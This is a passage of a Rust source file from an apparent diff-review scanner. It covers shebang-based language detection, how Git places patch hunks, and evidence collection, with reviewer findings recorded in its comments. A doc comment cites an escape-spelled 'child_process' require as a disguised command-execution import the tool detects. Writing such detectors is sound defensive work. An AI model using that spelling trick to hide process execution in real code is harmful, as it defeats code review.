    "{it}.{todo}(",
    "{test}.{todo}(",
    "{xit}(",
    "{xtest}(",
    "{xdescribe}(",
    "{expect}(true).{toBe}(true)",
    "{expect}(true).{toEqual}(true)",
    "{assert}(true)",
    "{assert}.{ok}(true)",
];

/// The keywords [`imports_module`] reads, marked as [`SPELLED_JS`] marks a token: `require` is a
/// name (`\u0072equire("child_process")` is a call of it to node), `import` and `from` are
/// keywords.
const IMPORT_KEYWORDS: [&str; 3] = ["{require}", "import", "from"];

/// The keywords [`imports_module`] reads: [`IMPORT_KEYWORDS`] without their marks (a test holds
/// the two equal).
const IMPORT_NAMES: [&str; 3] = ["require", "import", "from"];

/// The marked form of `token` of a rule that reads code in `language`, if it has one.
fn spelled_token(language: Language, token: &str) -> Option<&'static str> {
    let table = match language {
        Language::Python => SPELLED_PYTHON,
        Language::JavaScript => SPELLED_JS,
        _ => return None,
    };
    table
        .iter()
        .copied()
        .find(|marked| crate::spelled::marks(marked, token))
}

std::thread_local! {
    /// How often this thread went through every hunk of a file to learn something of the
    /// file as a whole ([`file_walks`]).
    static FILE_WALKS: std::cell::Cell<u64> = const { std::cell::Cell::new(0) };
}

/// Notes one pass over every hunk of a file.
fn walked() {
    FILE_WALKS.with(|walks| walks.set(walks.get() + 1));
}

/// How many times this thread has gone through every hunk of a file to learn something of
/// the file as a whole: the language of a file whose name gives none ([`FileKinds`]) and
/// which hunks are read together ([`joined_hunks`]). For tests that hold the cost of a view:
/// a view of hunks picked by path or by address may make such a pass once for a file, and
/// never once for each hunk it shows. Round 15 asked for the language of a file in
/// [`hunk_signals_alone`], for each hunk, and a page of 2,768 hunks of a file with no
/// extension took 26 s where it had taken 0.3 s (eighth independent review, IR8-M-2); no
/// test counted.
#[doc(hidden)]
#[must_use]
pub fn file_walks() -> u64 {
    FILE_WALKS.with(std::cell::Cell::get)
}

/// The kinds a file is read as and the rules each kind admits, worked out once for the file
/// ([`FileKinds::of`]) and handed to whatever reads its hunks one at a time
/// ([`hunk_signals_alone`]).
pub struct FileKinds(Vec<(FileKind, Vec<&'static Rule>)>);

impl FileKinds {
    /// The kinds of `file`. For a file whose name gives no language this looks at the first
    /// line of every hunk (a shebang there names one), so its cost is the number of hunks
    /// of the file: a caller that reads many hunks of one file asks once.
    #[must_use]
    pub fn of(file: &ReviewFile) -> Self {
        Self(
            FileKind::readings(file)
                .into_iter()
                .map(|kind| {
                    let rules = RULES.iter().filter(|r| kind.admits(r.scope)).collect();
                    (kind, rules)
                })
                .collect(),
        )
    }
}

/// What a file is, for rule scopes.
struct FileKind {
    language: Option<Language>,
    ci_workflow: bool,
    build_script: bool,
    package_json: bool,
    cargo: Option<Cargo>,
}

/// Which of Cargo's files a file is ([`Scope::CargoFile`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Cargo {
    /// `Cargo.toml`.
    Manifest,
    /// `.cargo/config.toml` or `.cargo/config`.
    Config,
}

impl Cargo {
    fn of(path: &str) -> Option<Self> {
        let name = path.rsplit('/').next().unwrap_or(path);
        if name == "Cargo.toml" {
            return Some(Self::Manifest);
        }
        (matches!(name, "config.toml" | "config")
            && path[..path.len() - name.len()]
                .strip_suffix(".cargo/")
                .is_some_and(|above| above.is_empty() || above.ends_with('/')))
        .then_some(Self::Config)
    }
}

impl FileKind {
    /// The kind release 0.8.4 reads `file` as, by the rule of every release up to it: the
    /// first of [`Self::readings`]. It looks at the first hunk alone.
    fn of(file: &ReviewFile) -> Self {
        let path = file.path.as_str();
        let name = path.rsplit('/').next().unwrap_or(path);
        // A shebang is read from the first line of a new side that starts at line 1.
        let first_line = file
            .patch_twin
            .hunks
            .first()
            .filter(|h| h.new_start == Some(1))
            .and_then(|h| h.lines.iter().find(|l| l.kind != PatchLineKind::Removed))
            .map(|l| l.text.as_str());
        // One extension table: the lexical layer's.
        let yaml = Language::of(path, None) == Some(Language::Yaml);
        let generated = crate::risk::is_generated_or_vendored(path);
        Self {
            language: Language::of(path, first_line),
            ci_workflow: ((path.starts_with(".github/workflows/")
                || path.contains("/.github/workflows/"))
                && yaml)
                || name == ".gitlab-ci.yml",
            // These two are path-scoped (the file's role, not its tokens), so like every path
            // signal they do not apply under a generated or vendored path. Token rules do.
            build_script: (name == "build.rs" || name == "setup.py") && !generated,
            package_json: name == "package.json" && !generated,
            cargo: Cargo::of(path),
        }
    }

    /// The kinds `file` is read as, the one release 0.8.3 read it as first. There is one,
    /// unless the file's name gives no language: then a shebang does, and no number in a
    /// hunk header says which line of the file a line of a hunk is.
    ///
    /// - First, the language by the release's rule, which is kept exactly, since it is the
    ///   floor: the shebang on the first line of the new side of the first hunk, if that
    ///   hunk's header says its new side starts at line 1. It may be no language.
    /// - Then every other language that a shebang names on the first line of the old side or
    ///   of the new side of ANY hunk. Git starts looking for a hunk at its new position and
    ///   puts it where its lines are: `@@ -4,3 +1,5 @@` whose first line is `#!/bin/sh` goes
    ///   to line 1 of a script that begins so, in silence, and so does the same hunk with
    ///   `+4` or written second in its section. The numbers are hints; the text is there.
    ///
    /// The file is read under each kind and what the readings find is united
    /// ([`file_found`]), as for every further reading. Two hunks that name two languages are
    /// two kinds. The cost is a hunk in the middle of a file with no extension whose first
    /// line reads as a shebang (a script quoted in a text): the file is then read as that
    /// language too.
    ///
    /// Round 14 took the shebang from the first hunk only where `placed_at_top` put it at
    /// the top, which rests on the header's OLD number: `@@ -4,3 +1,5 @@` then had no
    /// language at all, and a fetch and an `eval` that release 0.8.3 and round 13 report
    /// went unreported (seventh independent review, IR7-H-1). Before that the rule was the
    /// release's alone, which the other false number (`+4`) and the order of hunks defeat.
    ///
    /// For a file whose name gives no language this looks at every hunk of the file, so it
    /// is asked once for a file and never once for each of its hunks ([`FileKinds`]).
    fn readings(file: &ReviewFile) -> Vec<Self> {
        let path = file.path.as_str();
        if let Some(language) = Language::of(path, None) {
            return vec![Self::with(path, Some(language))];
        }
        walked();
        let shebang = |line: Option<&PatchLine>| {
            line.and_then(|line| Language::of(path, Some(line.text.as_str())))
        };
        let hunks = &file.patch_twin.hunks;
        let released = hunks
            .first()
            .filter(|hunk| hunk.new_start == Some(1))
            .and_then(|hunk| {
                shebang(
                    hunk.lines
                        .iter()
                        .find(|line| line.kind != PatchLineKind::Removed),
                )
            });
        let mut languages = vec![released];
        for hunk in hunks {
            for other in [PatchLineKind::Removed, PatchLineKind::Added] {
                let named = shebang(hunk.lines.iter().find(|line| line.kind != other));
                if named.is_some() && !languages.contains(&named) {
                    languages.push(named);
                }
            }
        }
        languages
            .into_iter()
            .map(|language| Self::with(path, language))
            .collect()
    }

    /// The kind of a file at `path` read as `language`.
    fn with(path: &str, language: Option<Language>) -> Self {
        let name = path.rsplit('/').next().unwrap_or(path);
        // One extension table: the lexical layer's.
        let yaml = Language::of(path, None) == Some(Language::Yaml);
        let generated = crate::risk::is_generated_or_vendored(path);
        Self {
            language,
            ci_workflow: ((path.starts_with(".github/workflows/")
                || path.contains("/.github/workflows/"))
                && yaml)
                || name == ".gitlab-ci.yml",
            // These two are path-scoped (the file's role, not its tokens), so like every path
            // signal they do not apply under a generated or vendored path. Token rules do.
            build_script: (name == "build.rs" || name == "setup.py") && !generated,
            package_json: name == "package.json" && !generated,
            cargo: Cargo::of(path),
        }
    }

    /// The rules of release 0.8.3 that this file admits, if it is a Rust file
    /// ([`LEGACY_RUST_RULES`]; picked once for a file, not once for each of its hunks).
    fn legacy_rules(&self) -> Vec<&'static Rule> {
        LEGACY_RUST_RULES
            .iter()
            .filter(|rule| self.language == Some(Language::Rust) && self.admits(rule.scope))
            .collect()
    }

    fn admits(&self, scope: Scope) -> bool {
        match scope {
            Scope::Any => true,
            Scope::Languages(languages) => self.language.is_some_and(|l| languages.contains(&l)),
            Scope::CiWorkflow => self.ci_workflow,
            Scope::BuildScript => self.build_script,
            Scope::PackageJson => self.package_json,
            Scope::CargoFile => self.cargo.is_some(),
            Scope::CargoManifest => self.cargo == Some(Cargo::Manifest),
        }
    }
}

/// Every piece of evidence in `file`, in hunk order, then line order, then rule order, with no
/// duplicates and no cap (callers cap what they print with [`MAX_EVIDENCE_PER_FILE`]). The
/// items release 0.8.3 reported are marked ([`Evidence::released`]) and stand in this list in
/// the order that release gave them: it went by hunk, then line, then signal, as this does,
/// and the signals it had come first in [`EvidenceSignal::ALL`], in its order.
///
/// The answer for a hunk comes from the texts it stands in (`joined_texts`): that hunk, and the
/// hunks of its file that no unseen line parts it from. There is no budget shared by the
/// hunks of a file or the files of a review for these, so their answer does not depend on what
/// else the review holds or on the order it is read in. (While a parser read the hunks, a
/// review had a plan that said which hunks it might read, and every caller had to pass it.)
///
/// Each hunk is also read as release 0.8.4 reads it ([`HunkLabels`]), and what that reading
/// finds is united with the rest. That reading carries what a hunk of a file the patch creates
/// leaves open into the next within a bound shared by the files of a patch
/// ([`CarriedShares`]): `file` is read here as the only file of its patch, with the whole of
/// it. [`crate::rank`] reads each file of a patch with its share of it.
#[must_use]
pub fn file_evidence(file: &ReviewFile) -> Vec<Evidence> {
    file_evidence_marked(file, Share::Own).0
}

/// Not part of the API, and may change (the fuzz crate uses it). For each item of
/// [`file_evidence`], in its order: whether the reading every release up to 0.8.3 had finds
/// it ([`Evidence::released`]). A ranked file's bounded list holds those items first
/// ([`crate::RankedFile`]), so it never lists fewer of them than 0.8.3 listed; the
/// `evidence_scan` fuzz target holds that with this. `file` is read as the only file of its
/// patch, as by [`file_evidence`].
#[doc(hidden)]
#[must_use]
pub fn file_evidence_released(file: &ReviewFile) -> Vec<bool> {
    file_evidence_marked(file, Share::Own).1
}

/// [`file_evidence`], and beside it, item for item, whether the item is a released finding
/// ([`Evidence::released`]); with the hunks the reading of release 0.8.4 reads together that
/// `share` says.
pub(crate) fn file_evidence_marked(file: &ReviewFile, share: Share) -> (Vec<Evidence>, Vec<bool>) {
    // S3.27.h: a binary change whose text with a few stray bytes the acquisition read lossily
    // has no hunk of its own; its code evidence is read from that reading, as from a text file
    // of the same path (no binary marker, no payload)
    if file.patch_twin.hunks.is_empty()
        && file
            .patch_twin
            .stray_text
            .as_ref()
            .is_some_and(|hunks| !hunks.is_empty())
    {
        let mut text = file.clone();
        text.patch_twin.hunks = text.patch_twin.stray_text.take().unwrap_or_default();
        text.patch_twin.binary_body.clear();
        text.patch_twin
            .metadata
            .retain(|meta| !deep_diff_forge_core::is_binary_marker(meta));
        return file_evidence_marked(&text, Share::Own);
    }
    let hunks = &file.patch_twin.hunks;
    let mut out: Vec<Evidence> = Vec::new();
    for (hunk, hits) in hunks.iter().zip(hunk_hits(file, share)) {
        let mut address = None;
        // Each (side, signal, line) is in `hits` once and items of different hunks differ in
        // `hunk`, so there is nothing to deduplicate: a scan of `out` per item made a patch of
        // 160k matching lines take 4.8 s.
        for hit in hits {
            let address = address
                .get_or_insert_with(|| hunk.address(&file.path))
                .clone();
            out.push(Evidence {
                signal: hit.signal,
                basis: hit.basis,
                hunk: hunk.id,
                address,
                side: hit.side,
                line: hit.number,
                test_likely: hit.signal == S::PanicPathAdded && hit.side == Side::New && hit.likely,
                released: hit.released,
                read_now: hit.read_now,
                panic_forms: if hit.signal == S::PanicPathAdded {
                    PanicForms::of(hit.forms)
                } else {
                    PanicForms::None
                },
            });
        }
    }
    let marks = out.iter().map(|item| item.released).collect();
    (out, marks)
}

/// What every reading finds in each hunk of `file`, read with `share`: the readings of the
/// integrity signals, the reading of release 0.8.4, and, for a section of a path that the
/// patch writes in several sections Git applies in order, what the reading of those sections
/// as one file finds in its hunks ([`CarriedShares`]).
fn hunk_hits(file: &ReviewFile, share: Share) -> Vec<Vec<Hit>> {
    let mut released = HunkLabels::sharing(file, share);
    let joined = match share {
        Share::Of(_, joined) => joined,
        Share::Own => &[],
    };
    let found = file_found(file, &joined_texts(file), None);
    let hunks = &file.patch_twin.hunks;
    let mut all = Vec::with_capacity(hunks.len());
    for (index, (hunk, hits)) in hunks.iter().zip(&found).enumerate() {
        let hits = unite(hits, &hits_of_items(hunk, &released.matches(index)));
        all.push(match joined.get(index) {
            Some(more) => unite(&hits, more),
            None => hits,
        });
    }
    all
}

/// The items the reading of release 0.8.4 found in `hunk` (`items`, in the order of its lines)
/// as hits, each at the place of its line in the hunk, so that [`unite`] takes them with the
/// hits of the other readings. An item the reading of 0.8.3 finds keeps its mark.
fn hits_of_items(hunk: &PatchHunk, items: &[Item]) -> Vec<Hit> {
    let mut lines = hunk.lines.iter().enumerate();
    let mut at_line: Option<(usize, Side, u32)> = None;
    let mut hits = Vec::with_capacity(items.len());
    for &(side, signal, number, released) in items {
        // The items are in the order of the lines, each line's together: go on to its line.
        while at_line.is_none_or(|(_, s, n)| (s, n) != (side, number)) {
            let Some((at, line)) = lines.next() else {
                return hits;
            };
            at_line = match line.kind {
                PatchLineKind::Added => line.new_line.map(|n| (at, Side::New, n)),
                PatchLineKind::Removed => line.old_line.map(|n| (at, Side::Old, n)),
                PatchLineKind::Context => None,
            };
        }
        if let Some((at, _, _)) = at_line {
            hits.push(Hit {
                at,
                side,
                signal,
                number,
                basis: Basis::Lexical,
                likely: false,
                from_code: false,
                released,
                read_now: false,
                forms: rust_tokens::BY_CALL,
                spelled_only: false,
            });
        }
    }
    hits
}

/// The signals in `one` or in `other`, in [`EvidenceSignal::ALL`] order.
fn either(one: &[EvidenceSignal], other: &[EvidenceSignal]) -> Vec<EvidenceSignal> {
    EvidenceSignal::ALL
        .into_iter()
        .filter(|signal| one.contains(signal) || other.contains(signal))
        .collect()
}

/// The distinct signals in hunk `index` of `file`, in [`EvidenceSignal::ALL`] order: the labels
/// the outline and hunk views show; `None` if the file has no such hunk. The same scan as
/// [`file_evidence`], of the texts this hunk stands in and no others, so a view never
/// disagrees with the rank. What it costs: a pass over the file's hunk headers to find those
/// texts, and one reading of each (the hunk alone, and each run it is in, whole: what stands
/// before the hunk in a run decides how it starts, and what stands after it can complete a
/// construct it begins and decides which starts the run is read from). So for a hunk of a
/// long run this is the cost of that run, not of the hunk; it is not the cost of the file,
/// since no other hunk is read alone. A caller that shows many hunks of one file asks
/// [`joined_hunks`] once, then [`hunk_signals_alone`] for each hunk that is not in it, and
/// scans the file once for the others.
///
/// The reading of release 0.8.4 ([`HunkLabels::new`]) is asked for this hunk too: for a hunk of
/// a file the patch creates in several hunks it goes through the hunks before it, as far as
/// the bound, and for any other hunk it reads the hunk alone.
///
/// The hunk is named by its place in the file. (Until 2026-11-15 it was passed by reference
/// and looked for by its address in memory: a copy of the hunk was not found, and was then
/// read alone with no word of it. Seventh independent review, IR7-L-4.)
#[must_use]
pub fn hunk_signals(file: &ReviewFile, index: usize) -> Option<Vec<EvidenceSignal>> {
    hunk_signals_with(file, index, HunkLabels::new(file))
}

/// Not part of the API, and may change: [`hunk_signals`] of `file` read with its share of its
/// patch's carried reading ([`HunkLabels::in_patch`]), `file` being the file at `at` of the
/// files `shares` was made from, as a view of the patch asks for one hunk.
#[doc(hidden)]
#[must_use]
pub fn hunk_signals_in_patch(
    file: &ReviewFile,
    index: usize,
    shares: &CarriedShares,
    at: usize,
) -> Option<Vec<EvidenceSignal>> {
    let signals = hunk_signals_with(file, index, HunkLabels::in_patch(file, shares, at, &[]))?;
    Some(either(&signals, &shares.joined_signals(at, index)))
}

/// [`hunk_signals`], with the reading of release 0.8.4 asked of `released`.
fn hunk_signals_with(
    file: &ReviewFile,
    index: usize,
    mut released: HunkLabels,
) -> Option<Vec<EvidenceSignal>> {
    file.patch_twin.hunks.get(index)?;
    let with: Vec<Text> = joined_texts(file)
        .into_iter()
        .filter(|text| text.hunks.contains(&index))
        .collect();
    let found = file_found(file, &with, Some(index));
    Some(either(&signals_of(&found[index]), &released.of(index)))
}

/// [`hunk_signals`] for a hunk that is a text of its own ([`joined_hunks`] does not name it):
/// the scan of that hunk alone, at the cost of that hunk and of nothing else. `None` if the
/// file has no hunk `index`. The reading of release 0.8.4 is asked of the hunk alone, which is
/// how it reads every hunk but those of a file the patch creates in several hunks
/// ([`HunkLabels::read_together`]): a caller asks [`hunk_signals`], or the file's evidence,
/// for those.
///
/// `kinds` are the kinds of this file, [`FileKinds::of`]`(file)`, which the caller works out
/// once for the file and passes for each of its hunks. (Round 15 worked them out here, and
/// for a file whose name gives no language that is a pass over every hunk of the file: a
/// view of the hunks of such a file by path cost the square of their number. Eighth
/// independent review, IR8-M-2.)
#[must_use]
pub fn hunk_signals_alone(
    file: &ReviewFile,
    index: usize,
    kinds: &FileKinds,
) -> Option<Vec<EvidenceSignal>> {
    let hunk = file.patch_twin.hunks.get(index)?;
    let lines: Vec<&PatchLine> = hunk.lines.iter().collect();
    let top = placed_at_top(file.status, hunk, index == 0);
    let mut found = Vec::new();
    for (kind, rules) in &kinds.0 {
        found = unite(&found, &text_hits(&lines, top, kind.language, rules));
        if kind.language == Some(Language::Rust) {
            found = unite(&found, &released_hits(hunk, &kind.legacy_rules()));
        }
    }
    // Release 0.8.4 read the file as the first kind, which is the kind of its own rule.
    let released = kinds.0.first().map_or_else(Vec::new, |(kind, _)| {
        let rules: Vec<&Rule> = RELEASED_RULES
            .iter()
            .filter(|rule| kind.admits(rule.scope))
            .collect();
        distinct(&hunk_matches(hunk, kind.language, &rules))
    });
    Some(either(&signals_of(&found), &released))
}

/// For each hunk of `file`, by its place: whether it is read together with another hunk of
/// the file (`joined_texts`). For such a hunk the evidence of the hunk alone is not the
/// evidence the file's scan gives it. (One flag a hunk: until 2026-11-15 this was the list of
/// their ids, which a caller kept as a set, and for a file of half a million joined hunks
/// that set was a tenth of the memory of a view.)
#[must_use]
pub fn joined_hunks(file: &ReviewFile) -> Vec<bool> {
    let mut joined = vec![false; file.patch_twin.hunks.len()];
    for text in &joined_texts(file) {
        for index in &text.hunks {
            joined[*index] = true;
        }
    }
    joined
}

/// The distinct signals of `hits`, in [`EvidenceSignal::ALL`] order.
fn signals_of(hits: &[Hit]) -> Vec<EvidenceSignal> {
    EvidenceSignal::ALL
        .into_iter()
        .filter(|signal| hits.iter().any(|hit| hit.signal == *signal))
        .collect()
}

/// Whether `hunk` is at the beginning of its file however the patch is applied, `first` saying
/// that it is the first hunk of its section. In a section that creates a file the first hunk
/// is, whatever its header says (the file is empty until that hunk is applied); the reader
/// takes no other hunk of such a section for the top, and joins them in the order written.
/// In any other section a hunk is when its OLD position is 0, or is 1 and the hunk holds an
/// old line: that is the one thing plain `git apply` reads the old position for.
///
/// One applier puts another hunk of a created file at the top all the same: plain
/// `git apply` refuses a created file with two hunks at `-0,0`, and `git apply
/// --unidiff-zero` applies it and puts the later hunk at line 1, ABOVE the earlier one, as for
/// an existing file (tenth independent review, IR10-L-1: `newtwotop.patch`, `()` written
/// first and `opt.unwrap` second, gives a file that holds the call, and nothing reports it;
/// `newtop-natural.patch`, the two the other way round, gives a file with no call, and the
/// join in the order written reports one). Both are declared with the hunks at old position 0
/// of an existing file, below: a writer's.
///
/// Nothing else in a header says where a hunk goes. Git looks for the hunk's old lines,
/// starting at the NEW position and going outward, and puts the hunk at the nearest place
/// that has them. So a hunk this function does not call the top can be at the top all the
/// same (`@@ -9,4 +1,5 @@` goes to line 1 of a file whose first four lines are its old
/// lines, with no message), and no number says that it is not. A fragment is therefore read
/// so that it loses nothing the top reading has: from code like the top; from the top of a
/// file too when its first line is a shebang; and the language of a file with no extension
/// comes from a shebang on the first line of any hunk ([`FileKind::readings`]).
///
/// A hunk of added lines only with old position 1 (`@@ -1,0 +2,3 @@`) is not the top. Plain
/// `git apply` refuses it on a file that has lines; `git apply --unidiff-zero`, which is how a
/// `git diff -U0` patch is applied, puts it AFTER line 1.
///
/// A section can have several hunks that this function calls the top (two at old position
/// 0; one at 0 and one at 1 that holds an old line). Plain `git apply` refuses such a patch
/// on a file that has lines. `git apply --unidiff-zero` applies it: every hunk at old
/// position 0 goes to line 1, the one written later above the one written earlier, and a
/// hunk at old position 1 under them. Each is read here as the top and joined to nothing,
/// so a construct cut by two of them is not found, and a second one that stands under a
/// comment the first leaves open is read from code. That is declared, not read (ninth
/// independent review, IR9-M-1; a test pins it, with the Git runs), and so is the same stack
/// in a created file (IR10-L-1, above).
///
/// Until 2026-11-14 a side counted as the top of its file when its own first line had the
/// number 1, and for the new side that number is the `+N` of the header, which is the patch
/// writer's word: `@@ -9,4 +1,5 @@` is applied at line 9 when its old lines are there and
/// not at line 1 (sixth independent review, IR6-H-1). Round 14 wrote in this place that Git
/// looks near the OLD position and never uses the new one. It is the other way round
/// (seventh independent review, IR7-L-3, and the runs in the test
/// `the_top_of_a_file_is_where_git_must_put_the_hunk`); the rule was right and stays.
fn placed_at_top(status: FileStatus, hunk: &PatchHunk, first: bool) -> bool {
    if status == FileStatus::Added {
        // The file is empty until its first hunk is applied, and never again.
        return first;
    }
    match hunk.old_start {
        Some(0) => true,
        Some(1) => hunk
            .lines
            .iter()
            .any(|line| line.kind != PatchLineKind::Added),
        _ => false,
    }
}

/// One text of a file: one hunk, or hunks that no unseen line parts, in the order the file
/// has them.
#[derive(Debug, PartialEq, Eq)]
struct Text {
    /// The indices of its hunks in the file's list.
    hunks: Vec<usize>,
    /// Its first hunk is at the beginning of the file ([`placed_at_top`]).
    top: bool,
}

/// The texts of `file`: every way its hunks are read. Each hunk alone, and then the joined
/// texts ([`joined_texts`]). (For the tests that say what the texts of a file are; the scan
/// holds no entry for a hunk alone.)
#[cfg(test)]
fn texts(file: &ReviewFile) -> Vec<Text> {
    (0..file.patch_twin.hunks.len())
        .map(|index| Text {
            hunks: vec![index],
            top: placed_at_top(file.status, &file.patch_twin.hunks[index], index == 0),
        })
        .chain(joined_texts(file))
        .collect()
}

/// The texts of `file` that are more than one hunk: the further ways its hunks are read.
///
/// **Every hunk is a text of its own, always.** That is the reading of a hunk with unseen
/// lines before and after it: the reading every version before round 14 made, and the right
/// one wherever the hunks do not in fact stand together. No join takes it away. It needs no
/// entry here: [`texts_found`] reads each hunk alone as it goes, and a file of half a million
/// hunks does not hold half a million texts of one hunk for it (they took a fifth of the
/// memory of a scan of such a file).
///
/// **A join is a further reading.** Where plain `git apply` must put two hunks one straight
/// after the other, or their positions say it does, they are ALSO read as one text, as if
/// they were one hunk: the state of the lexer and the window of the reader of tokens run
/// across the join. Each item is still reported with the hunk and the line it stands in, and
/// what the readings find is united.
///
/// What plain `git apply` 2.56.0 does with a hunk (run in scratch repositories; the runs are
/// in the tests `the_top_of_a_file_is_where_git_must_put_the_hunk` and
/// `hunks_git_must_put_together_are_one_text`): it looks for the hunk's old lines, starting
/// at the hunk's NEW position and going outward, and puts the hunk at the nearest place that
/// has them. The old position is read for one thing only: 0, or 1, says the hunk must be at
/// the beginning. A hunk whose last line is not a context line must match at the END of the
/// file. So the text decides, and the numbers are where to look first.
///
/// - *Joins Git must make.* A hunk with no old line at all (only added lines) has nothing to
///   match but the end of the file. So such a hunk stands straight after the last earlier
///   hunk of its section that ended the file, whatever the numbers in its header say
///   (`@@ -50,0 +90,1 @@` after `@@ -0,0 +1,2 @@` is line 3). A section that creates a file
///   is therefore one text from line 1, however many hunks it is written as; so is a run of
///   such hunks at the end of an existing file, which is also what a `git diff -U0` patch of
///   added lines is to plain `git apply` (it needs `--unidiff-zero` to go where it was cut
///   from, and there each of its hunks is a fragment: the reading of every hunk alone).
/// - *Joins on a hint.* Anywhere else two hunks may touch (the second begins on the line
///   after the last line of the first) and the patch cannot prove it. Its numbers say so
///   when they are honest, and Git obeys neither number of a hunk whose old position is 2
///   or more. Both are taken as hints: hunks are read as one text when their OLD positions
///   say that one follows the other, and when their NEW positions say so, in whatever order
///   the patch has them. A hunk with no line on a side says the line it stands after, as a
///   later hunk and as an earlier one (`@@ -2,0 +3,1 @@` and then `@@ -3,1 +4,1 @@`: plain
///   Git refuses the pair and `git apply --unidiff-zero` puts them together. Round 14
///   joined that pair only when it was written the other way round: seventh independent
///   review, IR7-M-2).
///
///   The hints are taken twice. Once for plain `git apply`: the joins Git must make stand,
///   and a number adds to them where it does not contradict them. And once for an applier
///   that goes by the numbers alone (`git apply --unidiff-zero` puts a hunk with no old line
///   at its new position and not at the end of the file; at line 1, when its old position
///   is 0, which no join models: see below): there the numbers join whatever
///   they name, nothing has to be at the end, and a hunk with no line on a side stands
///   between the hunk that ends before its place and the hunk that begins there. And round
///   14's own joins (old numbers, hunks with old lines only, the first that ends before a
///   position) are made by its own rule beside these, so that no later hint takes one of
///   them away ([`hinted_joins`]).
///
/// **The bound.** A hunk stands in at most seven texts: alone; in the run Git must make; in
/// the run round 14's rule makes; and in one run for each of the two numbers under each of
/// the two ways of taking them. A run that two of these make is read once, so a patch whose
/// numbers are true and whose hunks have context is read alone and, where hunks touch, once
/// more. Within each kind of run a hunk has at most one hunk before it and one after it. So
/// a file costs at most seven readings of itself, however many hunks it has.
///
/// What this does not see, each of which takes a writer who sets out to:
///
/// - two hunks that touch while neither position of the second says so. A construct cut in
///   two by such a pair is read in two halves, and a hunk side is read as text that ends
///   there (`rust_tokens`): the construct is found only where one half holds it whole;
/// - two hunks that touch by a number, when another hunk that has lines on that side says
///   falsely that it ends before the same line and is written first, or says falsely that
///   it begins at that line and is written between the two ([`hinted_joins`]). A hunk with
///   no line on the side cannot do that (until round 16 it could);
/// - two or more hunks that are each the top of the file ([`placed_at_top`]), which
///   `git apply --unidiff-zero` stacks at line 1, and a created file written as several
///   hunks at old position 0, which it stacks the same way while the reader joins them in
///   the order written (IR10-L-1);
/// - a hunk that an applier puts INSIDE the lines another hunk showed. A hunk's lines are
///   read as lines that stand together. `git apply --unidiff-zero` puts a hunk of added
///   lines at its new number (at line 1, if its old position is 0), and that can be between
///   two lines of an earlier hunk
///   (`@@ -1,3 +1,4 @@` with `let v = opt.unwrap` as its third line, then `@@ -3,0 +4,1 @@`
///   with `();`: line 4 stands before the first hunk's last line, and the result holds the
///   call). Plain Git puts that second hunk at the end of the file. No reading here puts a
///   hunk between the lines of another (eighth independent review, IR8-M-4).
///
/// A `git diff` with context lines writes neither touching hunks nor a file's creation in
/// several hunks, so for such a patch every hunk is read alone and no other way; a
/// `git diff -U0` writes hunks of added lines only, and those are joined as above.
///
/// Until 2026-11-14 every hunk was read alone only, and a file created as two hunks hid a
/// call whose name ended the first and whose `()` began the second (sixth independent
/// review, IR6-H-3). Round 14 said in this place that Git places a hunk "by looking for its
/// old lines near the old position" and joined on old positions only; Git starts at the new
/// position (seventh independent review, IR7-L-3).
fn joined_texts(file: &ReviewFile) -> Vec<Text> {
    walked();
    let hunks = &file.patch_twin.hunks;
    let count = |index: usize, other: PatchLineKind| {
        hunks[index]
            .lines
            .iter()
            .filter(|line| line.kind != other)
            .count() as u64
    };
    let old_lines: Vec<u64> = (0..hunks.len())
        .map(|index| count(index, PatchLineKind::Added))
        .collect();
    let new_lines: Vec<u64> = (0..hunks.len())
        .map(|index| count(index, PatchLineKind::Removed))
        .collect();
    let top: Vec<bool> = hunks
        .iter()
        .enumerate()
        .map(|(index, hunk)| placed_at_top(file.status, hunk, index == 0))
        .collect();
    // The hunk each hunk must follow, and the hunks that have one that must follow them.
    let mut must_before: Vec<Option<usize>> = vec![None; hunks.len()];
    let mut must_followed = vec![false; hunks.len()];
    // The last hunk so far that must end the file.
    let mut ends_file: Option<usize> = None;
    for (index, hunk) in hunks.iter().enumerate() {
        if old_lines[index] == 0
            && !top[index]
            && let Some(earlier) = ends_file
        {
            must_before[index] = Some(earlier);
            must_followed[earlier] = true;
        }
        if hunk
            .lines
            .last()
            .is_none_or(|line| line.kind != PatchLineKind::Context)
        {
            ends_file = Some(index);
        }
    }
    // The runs of a kind of join: `before` names the hunk each hunk follows.
    let runs = |before: &[Option<usize>]| -> Vec<Vec<usize>> {
        let mut after: Vec<Option<usize>> = vec![None; hunks.len()];
        for (index, earlier) in before.iter().enumerate() {
            if let Some(earlier) = earlier {
                after[*earlier] = Some(index);
            }
        }
        (0..hunks.len())
            .filter(|index| before[*index].is_none())
            .map(|start| std::iter::successors(Some(start), |index| after[*index]).collect())
            .filter(|run: &Vec<usize>| run.len() > 1)
            .collect()
    };
    // The runs Git must make; the runs each side's numbers add to them; the runs each side's
    // numbers make by themselves. A run two of them make is read once.
    let mut joined = runs(&must_before);
    // The runs so far that begin with each hunk (six at most), so that a run made again is
    // found without a search of all of them: a patch can be all pairs.
    let mut begun: std::collections::HashMap<usize, Vec<usize>> = joined
        .iter()
        .enumerate()
        .map(|(place, run)| (run[0], vec![place]))
        .collect();
    let old_side: Vec<(Option<u32>, u64)> = hunks
        .iter()
        .zip(&old_lines)
        .map(|(hunk, lines)| (hunk.old_start, *lines))
        .collect();
    let new_side: Vec<(Option<u32>, u64)> = hunks
        .iter()
        .zip(&new_lines)
        .map(|(hunk, lines)| (hunk.new_start, *lines))
        .collect();
    let must = Some((must_before.as_slice(), must_followed.as_slice()));
    // Round 14's joins first, by its own rule and untouched by any later one; then the hints
    // of each number: beside the joins Git must make, as plain Git places hunks, and alone,
    // as the numbers order them.
    for before in [
        hinted_joins(&old_side, &top, must, Hints::Lined),
        hinted_joins(&old_side, &top, must, Hints::LinesFirst),
        hinted_joins(&new_side, &top, must, Hints::LinesFirst),
        hinted_joins(&old_side, &top, None, Hints::Positions),
        hinted_joins(&new_side, &top, None, Hints::Positions),
    ]
    .into_iter()
    .flatten()
    {
        for run in runs(&before) {
            let same_start = begun.entry(run[0]).or_default();
            if !same_start.iter().any(|place| joined[*place] == run) {
                same_start.push(joined.len());
                joined.push(run);
            }
        }
    }
    joined
        .into_iter()
        .map(|hunks| Text {
            top: top[hunks[0]],
            hunks,
        })
        .collect()
}

/// Which hunks may stand before a position and which hunks choose first, for
/// [`hinted_joins`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Hints {
    /// Round 14's rule, kept as it was: the first hunk of the patch that has lines on the side
